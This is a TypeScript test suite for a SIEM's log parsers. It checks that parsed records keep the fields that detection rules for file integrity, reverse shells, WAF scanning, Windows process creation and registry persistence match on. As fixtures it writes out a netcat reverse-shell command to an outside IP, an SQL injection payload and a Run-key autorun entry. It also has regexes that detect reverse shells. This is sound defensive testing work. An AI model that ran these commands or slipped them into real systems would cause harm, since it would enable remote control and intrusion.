/**
 * A parser must keep the field the detection actually keys on.
 *
 * The rule-vocabulary audit reports ~135 shipped rules that match a raw log line
 * but not the parsed one, and EVERY one of them is blocked on `message.regex`.
 * That is a single structural cause, not a pile of separate bugs: the parser
 * rewrites `message` into a normalized summary and the rule keys on vocabulary
 * that rewrite removed. This file pins the cases fixed so far.
 *
 * FILE INTEGRITY. Four shipped detections key on the changed path. They are
 * GENERIC rules — nothing about them is vendor-specific. They were originally
 * exposed as inert by a third-party HIDS parser that dropped the path; that
 * ingest was removed, because this deployment cannot collect from those agents
 * and ingest surface for telemetry nobody has is not coverage. The rules are
 * now exercised against the ExSIEM agent's own FIM output, which is the
 * file-integrity source that actually exists here.
 *
 * OSQUERY process_events. parseOsqueryJson resolved `cols.path || cols.cmdline`,
 * so the command line was reported only when the path was ABSENT — and
 * process_events almost always carries the path. The arguments are the whole
 * detection: /usr/bin/nc is a utility on most hosts, `nc -e /bin/bash <ip> 4444`
 * is a reverse shell. Three shipped reverse-shell rules could not fire.
 *
 * Coverage on paper is worse than no rule, because a missing rule gets noticed.
 *
 * WHAT THIS ASSERTS. Not the wording of any message — the property that made the
 * defects matter: the shipped rule regexes match the PARSED record, which is the
 * only form the detection engine ever sees. A reformat still passes; a
 * regression that stops satisfying the rules does not.
 *
 * Every fix here is checked against its NEAR MISS, because making a dropped
 * field visible is exactly how a latent over-broad rule becomes a live false
 * positive. A benign file change must not match the /etc/passwd rules, and a
 * benign execution must not match the reverse-shell rules.
 */

import { parseLogLine } from "../server/logParsers";

let passed = 0;
let failed = 0;
const fails: string[] = [];
function ok(cond: boolean, label: string): void {
  if (cond) { passed++; console.log(`  ✅ ${label}`); }
  else { failed++; fails.push(label); console.log(`  ❌ ${label}`); }
}

/** The shipped rule bodies these four detections use, verbatim. */
const RULES: Array<{ name: string; re: RegExp }> = [
  { name: "/etc/passwd or /etc/shadow Modified",           re: /(\/etc\/passwd|\/etc\/shadow|\/etc\/sudoers)/i },
  { name: "Linux /etc/passwd Modification",                re: /(\/etc\/passwd|\/etc\/shadow|\/etc\/sudoers|useradd|usermod)/i },
  { name: "Linux /etc/passwd or /etc/shadow Modification", re: /(\/etc\/passwd|\/etc\/shadow|\/etc\/sudoers)/i },
  { name: "Path Traversal Attack",                         re: /(\.\.\/\.\.\/|%2e%2e%2f|\/etc\/(passwd|shadow))/i },
];

/**
 * The ExSIEM agent's own file-integrity message, verbatim from
 * agent/exsiem-agent.js. Third-party HIDS ingest was removed — those agents
 * cannot be collected from in this deployment — so the coverage question that
 * matters is whether these generic FIM rules fire on OUR agent's output.
 */
function agentFimMessage(path: string): string {
  return `File integrity: watched file modified — ${path}`;
}

async function main(): Promise<void> {
  console.log("\n═══════════════════════════════════════════════════════════");
  console.log("  Parsers must keep the field the detection actually keys on");
  console.log("═══════════════════════════════════════════════════════════");

  // ── The generic FIM rules must fire on OUR agent's file-integrity events ──
  //
  // These four rules key on the path, and the agent states it. This is the
  // coverage that survives removing the third-party HIDS ingest: the rules were
  // always generic, and the endpoint agent is the FIM source this deployment
  // actually has.
  const fimMsg = agentFimMessage("/etc/passwd");
  console.log(`\n  agent FIM message: ${fimMsg}\n`);
  for (const r of RULES) {
    ok(r.re.test(fimMsg), `rule "${r.name}" fires on the agent's own FIM event`);
  }

  // Near miss: an ordinary file change must not match the /etc/passwd rules.
  const benignFim = agentFimMessage("/var/lib/app/cache.dat");
  const wrongly = RULES.filter((r) => r.re.test(benignFim)).map((r) => r.name);
  ok(wrongly.length === 0,
    `an ordinary file change does NOT match the /etc/passwd rules${wrongly.length ? ` (matched: ${wrongly.join(", ")})` : ""}`);

  // A THIRD-PARTY HIDS alert must keep the subject too.
  //
  // This block used to assert the opposite of what it now asserts: that no
  // Wazuh/OSSEC parser claimed the record, because third-party HIDS ingest had
  // been removed. It was later added back deliberately — Wazuh is one of the
  // most widely deployed open-source HIDS stacks and its alerts were reaching
  // the generic JSON fallback, arriving at `info` with no rule id — and this
  // assertion was never revisited. It then failed for the wrong reason: not
  // "the subject was dropped", which is what this file is named for, but "a
  // parser exists".
  //
  // And while it was failing for the wrong reason, the RIGHT one was true. The
  // Wazuh parser normalized a /etc/passwd integrity alert to
  // "Integrity checksum changed. rule=550 level=7 agent=db-primary" — dropping
  // syscheck.path, the file whose modification IS the detection — so every rule
  // below was inert on Wazuh FIM events, which is the most-used module of the
  // stack. A stale assertion did not merely fail to catch a defect; it occupied
  // the place where the check for it belonged.
  const hidsRecord: any = parseLogLine(JSON.stringify({
    timestamp: "2026-06-30T12:05:44.900+0000",
    rule: { level: 7, description: "Integrity checksum changed.", id: "550", groups: ["syscheck"] },
    agent: { id: "008", name: "db-primary", ip: "10.0.5.10" },
    syscheck: { path: "/etc/passwd", event: "modified" },
  }));
  ok(/wazuh/i.test(String(hidsRecord?.parserUsed ?? "")),
    `a Wazuh alert is claimed by its own parser, not the generic JSON fallback (got '${hidsRecord?.parserUsed}')`);
  ok(hidsRecord?.category === "file_integrity",
    `…and is categorised from rule.groups  [${hidsRecord?.category}]`);
  const hidsMsg = String(hidsRecord?.message ?? "");
  ok(/\/etc\/passwd/.test(hidsMsg),
    `…and the subject of the detection survives normalization  [${hidsMsg}]`);
  for (const r of RULES) {
    ok(r.re.test(hidsMsg), `rule "${r.name}" fires on the Wazuh FIM alert too`);
  }
  ok(String((hidsRecord?.fields as any)?.filePath ?? "") === "/etc/passwd",
    "…and the path is also a field, so a rule can match it structurally");
  // Near miss: an ordinary file must not match, or the rules above are vacuous.
  const benignHids: any = parseLogLine(JSON.stringify({
    timestamp: "2026-06-30T12:05:44.900+0000",
    rule: { level: 5, description: "Integrity checksum changed.", id: "550", groups: ["syscheck"] },
    agent: { id: "008", name: "db-primary", ip: "10.0.5.10" },
    syscheck: { path: "/var/lib/app/cache.dat", event: "modified" },
  }));
  const hidsWrong = RULES.filter((r) => r.re.test(String(benignHids?.message ?? ""))).map((r) => r.name);
  ok(hidsWrong.length === 0,
    `an ordinary file change in a Wazuh alert matches none of them${hidsWrong.length ? ` (matched: ${hidsWrong.join(", ")})` : ""}`);

  // ── osquery process_events: the ARGUMENTS, not just the executable ─────────
  //
  // parseOsqueryJson resolved `cols.path || cols.cmdline`, so the command line
  // was reported only when the path was absent — and process_events almost
  // always carries the path, so it was never reported. The distinction is the
  // whole detection: /usr/bin/nc is a utility on most hosts; `nc -e /bin/bash
  // <ip> 4444` is a reverse shell. Three shipped rules key on the arguments and
  // could not fire on any osquery process event.
  const OSQ_RULES: Array<{ name: string; re: RegExp }> = [
    { name: "Reverse Shell Detection",          re: /(nc\s+(-\w+\s+)*-e\b|\/bin\/(ba)?sh\s+-i|bash\s+-i\s*>&|\/dev\/tcp\/)/i },
    { name: "Reverse Shell Detected on Linux",  re: /(nc\b.*-e\b.*\/bin\/(ba)?sh|bash\s+-i|\/dev\/tcp\/)/i },
    { name: "Reverse Shell via Netcat",         re: /\bnc\b[^\n]*\s-e\s/i },
  ];
  const osqShell: any = parseLogLine(JSON.stringify({
    name: "process_events", hostIdentifier: "uptycs-linux-05", action: "added",
    columns: { pid: "9921", path: "/usr/bin/nc", cmdline: "nc -e /bin/bash 185.220.101.7 4444", uid: "0", username: "root" },
  }));
  const osqMsg = String(osqShell?.message ?? "");
  console.log(`\n  osquery message: ${osqMsg}\n`);
  ok(/path=\/usr\/bin\/nc/.test(osqMsg), "osquery still reports the executable path");
  for (const r of OSQ_RULES) {
    ok(r.re.test(osqMsg), `rule "${r.name}" matches the PARSED osquery event — the arguments were dropped before`);
  }

  // Near miss again: a benign execution must not gain a reverse-shell match, and
  // must not carry a redundant cmd= identical to path=.
  const osqBenign: any = parseLogLine(JSON.stringify({
    name: "process_events", hostIdentifier: "h1", action: "added",
    columns: { pid: "1", path: "/usr/bin/ls", cmdline: "/usr/bin/ls", username: "joe" },
  }));
  const benignOsq = String(osqBenign?.message ?? "");
  ok(!/cmd=/.test(benignOsq), "a command line identical to the path adds no duplicate cmd= field");
  const osqWrong = OSQ_RULES.filter((r) => r.re.test(benignOsq)).map((r) => r.name);
  ok(osqWrong.length === 0,
    `a benign execution does NOT match the reverse-shell rules${osqWrong.length ? ` (matched: ${osqWrong.join(", ")})` : ""}`);

  // A command line is attacker-controlled, and this string is fed to ~1750 rule
  // regexes on the hot path, so cmd= is capped.
  //
  // The length here is deliberate. A genuinely huge value (5 KB) never reaches
  // this parser at all — an upstream guard classifies the line as
  // `raw-oversized-token` and passes the original text through untouched, so
  // asserting the cap with one would be testing a parser that never ran. 600
  // characters is long enough to exercise the cap and short enough to reach the
  // code under test.
  const longArg = "B".repeat(600);
  const osqLong: any = parseLogLine(JSON.stringify({
    name: "process_events", hostIdentifier: "h1", action: "added",
    columns: { pid: "2", path: "/usr/bin/nc", cmdline: `nc ${longArg}`, username: "joe" },
  }));
  ok(String(osqLong?.parserUsed ?? "") === "osquery",
    `the 600-char case does reach the osquery parser (got '${osqLong?.parserUsed}')`);
  const cmdField = /cmd=(.*)$/.exec(String(osqLong?.message ?? ""))?.[1] ?? "";
  ok(cmdField.length > 0 && cmdField.length <= 300,
    `a long command line is capped at 300 chars (cmd= field is ${cmdField.length})`);

  // ── Proofpoint TAP: the attachment that was actually blocked ───────────────
  //
  // fields.fileName took messageParts[0], and Proofpoint lists the inline body
  // first — so a message whose malicious attachment was "Invoice_88213.pdf"
  // reported "text.txt". An analyst pivoting on the filename, or a responder
  // pulling the file to detonate, got the wrong name with nothing flagging it.
  //
  // Separately, threatsInfoMap[].threatType (the VECTOR: attachment / url /
  // messageText) sat last in a fallback chain behind .classification, so it was
  // never reached. "malware as an attachment" and "malware as a link" need
  // different response, and the record distinguishes them.
  // Wrapped in messagesBlocked[], which is the shape the TAP SIEM API actually
  // returns and what routes the record to this parser rather than the generic
  // proofpoint one.
  const pp: any = parseLogLine(JSON.stringify({ queryEndTime: "2026-08-07T17:00:00Z", messagesBlocked: [{
    sender: "billing@invoicesecure-mail.com",
    recipients: ["ap@acme.com"],
    subject: "Invoice 88213 past due",
    messageTime: "2026-08-07T16:45:20Z",
    threatsInfoMap: [{ classification: "malware", threatType: "attachment", threatStatus: "active" }],
    messageParts: [
      { contentType: "text/plain", disposition: "inline",   filename: "text.txt" },
      { contentType: "application/pdf", disposition: "attached", filename: "Invoice_88213.pdf" },
    ],
  }] }));
  ok(String(pp?.parserUsed) === "proofpoint-tap-json", `the TAP record is claimed by its parser (got '${pp?.parserUsed}')`);
  ok(pp?.fields?.fileName === "Invoice_88213.pdf",
    `fileName is the ATTACHED part, not the inline body (got '${pp?.fields?.fileName}')`);
  ok(pp?.fields?.threatVector === "attachment",
    `the delivery vector is kept alongside the classification (got '${pp?.fields?.threatVector}')`);
  ok(pp?.fields?.threatClassification === "malware",
    `the classification is still reported (got '${pp?.fields?.threatClassification}')`);

  // A message with no attached part must fall back rather than report nothing,
  // and must not invent a filename.
  const ppInline: any = parseLogLine(JSON.stringify({ queryEndTime: "2026-08-07T17:00:00Z", messagesBlocked: [{
    sender: "a@b.test", recipients: ["c@d.test"], subject: "hi",
    threatsInfoMap: [{ classification: "phish", threatType: "url" }],
    messageParts: [{ contentType: "text/plain", disposition: "inline", filename: "body.txt" }],
  }] }));
  ok(ppInline?.fields?.fileName === "body.txt",
    `with no attached part it falls back to the first named part (got '${ppInline?.fields?.fileName}')`);
  ok(ppInline?.fields?.threatVector === "url",
    `a link-borne threat reports vector=url, not attachment (got '${ppInline?.fields?.threatVector}')`);

  // ── AWS WAF: the request that earned the verdict ──────────────────────────
  //
  // The message was "BLOCK POST /login from 203.0.113.7" — the verdict and the
  // path, nothing about the request. Dropped: terminatingRuleId (which rule
  // fired, so an operator tuning a noisy WAF cannot tell what to tune),
  // httpRequest.args (the payload — `user=admin' OR 1=1` IS the injection), the
  // User-Agent (`sqlmap/1.7`), and the country the WAF had already resolved.
  //
  // Two shipped rules key on the User-Agent and could not fire on any WAF event.
  const WAF_RULES: Array<{ name: string; re: RegExp }> = [
    { name: "Web Application Vulnerability Scanner",        re: /(sqlmap|nikto|nmap|acunetix|nessus|burp|wpscan|dirbuster)/i },
    { name: "User Agent String Anomaly - Known Malware Tool", re: /(sqlmap|havij|metasploit|curl\/|python-requests|go-http-client)/i },
  ];
  const wafAttack: any = parseLogLine(JSON.stringify({
    timestamp: 1656597022000, webaclId: "arn:aws:wafv2:us-east-1:1:regional/webacl/a/b",
    terminatingRuleId: "SQLiRule", action: "BLOCK",
    httpRequest: { clientIp: "203.0.113.7", country: "CN", uri: "/login",
      args: "user=admin%27+OR+1%3D1", httpMethod: "POST",
      headers: [{ name: "Host", value: "example.com" }, { name: "User-Agent", value: "sqlmap/1.7" }] },
  }));
  const wafMsg = String(wafAttack?.message ?? "");
  console.log(`\n  waf message: ${wafMsg}\n`);
  ok(/^BLOCK POST \/login from 203\.0\.113\.7/.test(wafMsg),
    "the original verdict prefix is preserved — the request detail is appended, not substituted");
  ok(/rule=SQLiRule/.test(wafMsg), "the WAF rule that fired is named, so a noisy rule can be identified and tuned");
  ok(/args=user=admin%27/.test(wafMsg), "the payload that earned the block is present");
  for (const r of WAF_RULES) {
    ok(r.re.test(wafMsg), `rule "${r.name}" matches the PARSED WAF event — the User-Agent was dropped before`);
  }
  ok(wafAttack?.fields?.wafRule === "SQLiRule" && wafAttack?.fields?.userAgent === "sqlmap/1.7",
    "the rule and user-agent are also structured fields, not only message text");

  // Near miss: ordinary browser traffic must not match the scanner rules.
  const wafBenign: any = parseLogLine(JSON.stringify({
    timestamp: 1656597022000, webaclId: "arn:aws:wafv2:us-east-1:1:regional/webacl/a/b",
    action: "ALLOW",
    httpRequest: { clientIp: "198.51.100.4", country: "US", uri: "/index.html", args: "", httpMethod: "GET",
      headers: [{ name: "User-Agent", value: "Mozilla/5.0 (Macintosh) Safari/605.1" }] },
  }));
  const wafBenignMsg = String(wafBenign?.message ?? "");
  const wafWrong = WAF_RULES.filter((r) => r.re.test(wafBenignMsg)).map((r) => r.name);
  ok(wafWrong.length === 0,
    `a normal browser request does NOT match the scanner rules${wafWrong.length ? ` (matched: ${wafWrong.join(", ")})` : ""}`);
  ok(!/args=/.test(wafBenignMsg), "an empty query string adds no empty args= token");
  ok(!/rule=/.test(wafBenignMsg), "an ALLOW with no terminating rule adds no empty rule= token");

  // Attacker-controlled and fed to ~1750 regexes: both are capped.
  const wafLong: any = parseLogLine(JSON.stringify({
    timestamp: 1656597022000, terminatingRuleId: "R", action: "BLOCK",
    httpRequest: { clientIp: "203.0.113.9", uri: "/x", args: "q=" + "A".repeat(400), httpMethod: "GET",
      headers: [{ name: "User-Agent", value: "U".repeat(400) }] },
  }));
  const uaField = /ua=(.*?) args=/.exec(String(wafLong?.message ?? ""))?.[1] ?? "";
  const argsField = /args=(.*?)(?: country=|$)/.exec(String(wafLong?.message ?? ""))?.[1] ?? "";
  ok(uaField.length > 0 && uaField.length <= 200, `a long user-agent is capped (${uaField.length} chars)`);
  ok(argsField.length > 0 && argsField.length <= 200, `a long query string is capped (${argsField.length} chars)`);

  // ── Windows 4688: the command line, in the shape Windows actually emits ────
  //
  // process/cmdline/parent were extracted with TEXT-only patterns —
  // `NewProcessName[=:\s]+` needs =, : or whitespace after the name — but native
  // Windows event XML writes `<Data Name='NewProcessName'>…</Data>`, an
  // apostrophe then '>'. So every event arriving in the EVTX / Windows Event
  // Forwarding shape lost all three, and 4688 reduced to
  // "[EventID 4688] New process created — user=rharris".
  //
  // Process creation is the primary behavioural telemetry on Windows and the
  // command line is where the behaviour is: the corpus record is
  // `net user administrator /active:yes`, enabling the built-in Administrator
  // account, reported as "a process was created".
  const winXml = (cmd: string, proc = "C:\\Windows\\System32\\net.exe") =>
    `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>` +
    `<Provider Name='Microsoft-Windows-Security-Auditing'/><EventID>4688</EventID>` +
    `<Computer>MEMBER-SRV-02.corp.local</Computer></System><EventData>` +
    `<Data Name='SubjectUserName'>rharris</Data><Data Name='NewProcessId'>0x1a2c</Data>` +
    `<Data Name='NewProcessName'>${proc}</Data><Data Name='CommandLine'>${cmd}</Data>` +
    `<Data Name='ParentProcessName'>C:\\Windows\\System32\\cmd.exe</Data></EventData></Event>`;

  const w: any = parseLogLine(winXml("net user administrator /active:yes"));
  const wMsg = String(w?.message ?? "");
  console.log(`\n  windows 4688 (XML): ${wMsg}\n`);
  ok(/cmdline=net user administrator \/active:yes/.test(wMsg),
    "the command line survives the XML shape — it did not before, so no process rule could fire on EVTX input");
  ok(/process=C:\\Windows\\System32\\net\.exe/.test(wMsg), "the new process image is present");
  ok(/parent=C:\\Windows\\System32\\cmd\.exe/.test(wMsg), "the parent process is present");
  ok(/^\[EventID 4688\] New process created — user=rharris/.test(wMsg),
    "the original prefix is preserved — the context is appended, not substituted");

  // The key=value shape must keep working; the XML pattern is an addition, not a
  // replacement.
  const wKv: any = parseLogLine(
    "EventID=4688 Computer=SRV1 SubjectUserName=jdoe NewProcessName=C:\\Windows\\System32\\whoami.exe CommandLine=whoami /all");
  ok(/cmdline=whoami \/all/.test(String(wKv?.message ?? "")),
    "the key=value shape still extracts the command line (the text fallback is intact)");

  // Command lines routinely contain & " ' < >, which the XML escapes. A rule
  // looking for `&&` or a quoted path must see the real characters.
  const wEsc: any = parseLogLine(winXml("cmd.exe /c &quot;whoami&quot; &amp;&amp; net user"));
  const escMsg = String(wEsc?.message ?? "");
  ok(/&&/.test(escMsg) && !/&amp;/.test(escMsg),
    `XML entities in the command line are decoded (got: ${/cmdline=(.*)$/.exec(escMsg)?.[1] ?? "none"})`);

  // Near miss: an event with no process data must not gain empty tokens.
  const wNone: any = parseLogLine(
    `<Event><System><EventID>4624</EventID><Computer>SRV1</Computer></System>` +
    `<EventData><Data Name='TargetUserName'>svc</Data></EventData></Event>`);
  ok(!/process=|cmdline=|parent=/.test(String(wNone?.message ?? "")),
    "an event carrying no process data gains no empty process= / cmdline= tokens");

  // ── Sysmon registry events: the KEY, not just the tool that wrote it ───────
  //
  // The message was `cmdLine || image`, which is right for process creation and
  // wrong for everything else. A Sysmon registry event (12/13/14) has no
  // CommandLine, so the message fell back to the image and read, in full:
  //
  //     C:\Windows\System32\reg.exe
  //
  // The subject was in TargetObject — an autorun key — and the value written was
  // in Details. Both were dropped, so "Registry Run Key Persistence" and
  // "Windows Registry Run Key Persistence" could not fire on any Sysmon registry
  // event, and the analyst saw only that reg.exe had run.
  //
  // The regex below is the SHIPPED rule body, read out of correlation_rules
  // rather than paraphrased, so this asserts against what actually runs.
  const RUN_KEY_RE = new RegExp(
    "(?:((?:registry value set|reg(?:\\.exe)?\\s+add|set-itemproperty|new-itemproperty|regsetvalue)" +
    "[^\\n]{0,160}CurrentVersion[^\\n]{0,40}(Run|Winlogon)|HK(CU|LM)[^\\n]{0,80}" +
    "CurrentVersion\\\\(Run\\\\|Winlogon\\\\(Shell|Userinit))|\\bregistry\\b[^\\n]{0,20}\\brun\\b" +
    "[^\\n]{0,10}\\bkey\\b[^\\n]{0,30}(creat|add|set|writ)))", "i");

  const sysEvt = (eid: string, data: string) =>
    `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>` +
    `<Provider Name='Microsoft-Windows-Sysmon'/><EventID>${eid}</EventID>` +
    `<Computer>WKS-SYSMON-18</Computer></System><EventData>${data}</EventData></Event>`;

  const runKey: any = parseLogLine(sysEvt("13",
    `<Data Name='EventType'>SetValue</Data><Data Name='Image'>C:\\Windows\\System32\\reg.exe</Data>` +
    `<Data Name='TargetObject'>HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater</Data>` +
    `<Data Name='Details'>C:\\ProgramData\\updater.exe</Data><Data Name='User'>CORP\\svc_admin</Data>`));
  const runMsg = String(runKey?.message ?? "");
  console.log(`\n  sysmon registry: ${runMsg}\n`);
  ok(RUN_KEY_RE.test(runMsg),
    "the SHIPPED Run-key rule matches the parsed Sysmon registry event — it could not before");
  ok(/target=HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater/.test(runMsg),
    "the registry key that was written is named");
  ok(/details=C:\\ProgramData\\updater\.exe/.test(runMsg),
    "the value written to it is named — the payload the autorun will launch");
  ok(/^C:\\Windows\\System32\\reg\.exe/.test(runMsg),
    "the image still leads the message, so anything matching the old image-only form still matches");

  // Near miss — and this one has bitten before: surfacing a registry field is
  // exactly how an over-broad autorun rule starts firing on wallpaper changes.
  const benignReg: any = parseLogLine(sysEvt("13",
    `<Data Name='EventType'>SetValue</Data><Data Name='Image'>C:\\Windows\\explorer.exe</Data>` +
    `<Data Name='TargetObject'>HKCU\\Control Panel\\Desktop\\Wallpaper</Data>` +
    `<Data Name='Details'>C:\\Users\\joe\\bg.jpg</Data>`));
  const benignRegMsg = String(benignReg?.message ?? "");
  ok(/target=HKCU\\Control Panel/.test(benignRegMsg), "a benign registry write also names its key");
  ok(!RUN_KEY_RE.test(benignRegMsg),
    "an ordinary registry write does NOT match the Run-key rule — the fix must not turn autorun detection into an alert storm");

  // Process creation is unchanged: the command line still wins.
  const sysProc: any = parseLogLine(sysEvt("1",
    `<Data Name='Image'>C:\\Windows\\System32\\cmd.exe</Data><Data Name='CommandLine'>cmd /c whoami</Data>`));
  ok(String(sysProc?.message ?? "") === "cmd /c whoami",
    `a process-create event is untouched — cmdLine still wins (got '${sysProc?.message}')`);

  // An event with neither a command line nor an object still degrades to the
  // image rather than to an empty string.
  const sysBare: any = parseLogLine(sysEvt("5", `<Data Name='Image'>C:\\Windows\\System32\\svchost.exe</Data>`));
  ok(String(sysBare?.message ?? "") === "C:\\Windows\\System32\\svchost.exe",
    `an event with no object falls back to the image as before (got '${sysBare?.message}')`);

  // ── Azure Key Vault: WHICH secret, from WHICH vault ───────────────────────
  //
  // The message named the operation and the caller but never the object, so a
  // secret read was "operation=SecretGet result=Success". Ten reads of a
  // monitoring probe's token and one read of the production database password
  // were indistinguishable in the alert, the console and search. For a store
  // whose whole purpose is holding credentials, the name of the credential is
  // the event.
  //
  // No shipped rule is unblocked by this — the two audit candidates that pointed
  // here ("Kubernetes Secret Enumeration", "Ransomware File Extension Mass
  // Rename") are noise: this is Key Vault, not Kubernetes, and nothing is being
  // renamed. They matched the RAW text only because the URL contains the word
  // "secrets". This is a data-correctness fix, not a rule-count fix.
  const kvLine = (id?: string, resourceId = "/SUBSCRIPTIONS/A/RESOURCEGROUPS/PROD-RG/PROVIDERS/MICROSOFT.KEYVAULT/VAULTS/PROD-KV") =>
    JSON.stringify({
      time: "2026-06-30T21:15:00.000Z", resourceId, operationName: "SecretGet", category: "AuditEvent",
      resultType: "Success", callerIpAddress: "52.168.4.5",
      identity: { claim: { oid: "9f9f9f9f-1111-2222-3333-444455556666" } },
      ...(id ? { properties: { id } } : {}),
    });

  const kvSecret: any = parseLogLine(kvLine("https://prod-kv.vault.azure.net/secrets/db-password/abc123"));
  const kvMsg = String(kvSecret?.message ?? "");
  console.log(`\n  key vault: ${kvMsg}\n`);
  ok(String(kvSecret?.parserUsed) === "azure-key-vault-json",
    `the record is claimed by the Key Vault parser (got '${kvSecret?.parserUsed}')`);
  ok(/secret=db-password/.test(kvMsg), "the secret that was read is named");
  ok(/vault=prod-kv/.test(kvMsg), "the vault it was read from is named");
  ok(!/abc123/.test(kvMsg),
    "the object VERSION is dropped — it changes on every rotation and would fragment search by secret name");
  ok(/^\[Azure Key Vault\] operation=SecretGet result=Success/.test(kvMsg),
    "the original prefix is preserved — the object is appended, not substituted");

  // keys/ and certificates/ are labelled for what they are, not all called secrets.
  const kvKey: any = parseLogLine(kvLine("https://prod-kv.vault.azure.net/keys/signing-key/abc"));
  ok(/key=signing-key/.test(String(kvKey?.message ?? "")),
    `a key read is labelled key=, not secret= (got '${/(?:key|secret)=[^ ]*/.exec(String(kvKey?.message ?? ""))?.[0]}')`);

  // Operations with no object URL (VaultGet, AccessPolicy) still name the vault,
  // taken from the ARM resource id, rather than reporting nothing.
  const kvNoId: any = parseLogLine(kvLine(undefined));
  ok(/vault=PROD-KV/.test(String(kvNoId?.message ?? "")),
    "an operation with no object URL still names the vault from the ARM id");
  ok(!/secret=|key=|certificate=/.test(String(kvNoId?.message ?? "")),
    "…and does not invent an object name it does not have");

  // ── CrowdStrike Spotlight: what to patch, and a token that lied ───────────
  //
  // Two defects in one message. The parser read host_info.platform_name, but the
  // Spotlight API returns host_info.platform — so every finding printed a bare
  // `platform=` with nothing after it. An empty key= token is worse than no
  // token: it reads as "the platform is unknown" when the record states it.
  //
  // And apps[].product_name_version — "OpenSSL 1.1.1n", the vulnerable software
  // — was dropped entirely. That is the single most actionable field on a
  // vulnerability finding: the alert said a CVE exists on a host without saying
  // what to patch, so acting on any finding meant a round-trip to the console.
  //
  // No shipped rule is unblocked here. The two audit candidates pointing at this
  // record are noise: "Container Image with Critical CVE Deployed" (this is a
  // host finding, not a container image) and "SIEM Alert - High Priority".
  const csFinding = (hostInfo: any, apps?: any) => JSON.stringify({
    id: "x", status: "open", created_timestamp: "2024-04-28T03:11:52Z",
    cve: { id: "CVE-2023-0286", base_score: 7.4, severity: "HIGH" },
    host_info: hostInfo, ...(apps ? { apps } : {}),
  });

  const cs: any = parseLogLine(csFinding(
    { hostname: "WIN-APP-PRD-04", local_ip: "10.20.14.87", platform: "Windows" },
    [{ product_name_version: "OpenSSL 1.1.1n" }]));
  const csMsg = String(cs?.message ?? "");
  console.log(`\n  spotlight: ${csMsg}\n`);
  ok(/platform=Windows/.test(csMsg),
    "host_info.platform is read — the API's actual field name, which printed empty before");
  ok(/product=OpenSSL 1\.1\.1n/.test(csMsg),
    "the vulnerable software is named — the one field that says what to patch");
  ok(/^\[CrowdStrike Spotlight\] CVE-2023-0286 cvss=7\.4 severity=HIGH host=WIN-APP-PRD-04/.test(csMsg),
    "the existing CVE/score/severity/host prefix is unchanged");

  // The legacy field name must keep working — this is an addition, not a swap.
  const csLegacy: any = parseLogLine(csFinding({ hostname: "H2", platform_name: "Linux" }));
  ok(/platform=Linux/.test(String(csLegacy?.message ?? "")),
    "host_info.platform_name still works (the legacy name is not dropped)");

  // Absent values must produce NO token, rather than the empty one that started this.
  const csBare: any = parseLogLine(csFinding({ hostname: "H3" }));
  const bareMsg = String(csBare?.message ?? "");
  ok(!/platform=/.test(bareMsg), "a finding with no platform emits no empty platform= token");
  ok(!/product=/.test(bareMsg), "a finding with no apps emits no empty product= token");
  ok(/status=open/.test(bareMsg), "…and the rest of the message is intact");

  report();
}

function report(): void {
  console.log("\n═══════════════════════════════════════════════════");
  console.log(`  Parser detection-subject: ${passed} passed, ${failed} failed`);
  console.log("═══════════════════════════════════════════════════");
  if (failed > 0) {
    console.log("\nFailures:\n  - " + fails.join("\n  - "));
    console.log("\nA parser that drops the subject of a detection makes that rule inert,");
    console.log("however many such rules are shipped.");
    process.exit(1);
  }
  console.log("\n✅ the subject of each detection reaches the rules that need it.");
}

main().then(() => process.exit(0)).catch((e) => { console.error(e); process.exit(1); });
